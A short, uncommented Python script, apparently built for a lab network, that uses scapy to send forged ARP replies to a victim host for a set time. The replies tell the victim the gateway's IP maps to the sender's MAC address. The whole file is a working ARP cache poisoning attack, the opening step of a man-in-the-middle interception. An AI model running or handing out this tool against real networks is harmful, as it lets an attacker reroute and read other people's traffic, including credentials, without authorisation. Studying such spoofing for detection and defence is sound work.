import sys, time
from scapy.all import Ether, ARP, sendp, get_if_hwaddr
IF, GW, VIC = "enp0s3", "10.10.10.1", "10.10.10.10"
dur, gap = float(sys.argv[1]), float(sys.argv[2])
mac = get_if_hwaddr(IF); end = time.time() + dur
while time.time() < end:
    sendp(Ether(src=mac) / ARP(op=2, hwsrc=mac, psrc=GW, pdst=VIC), iface=IF, verbose=0)
    time.sleep(gap)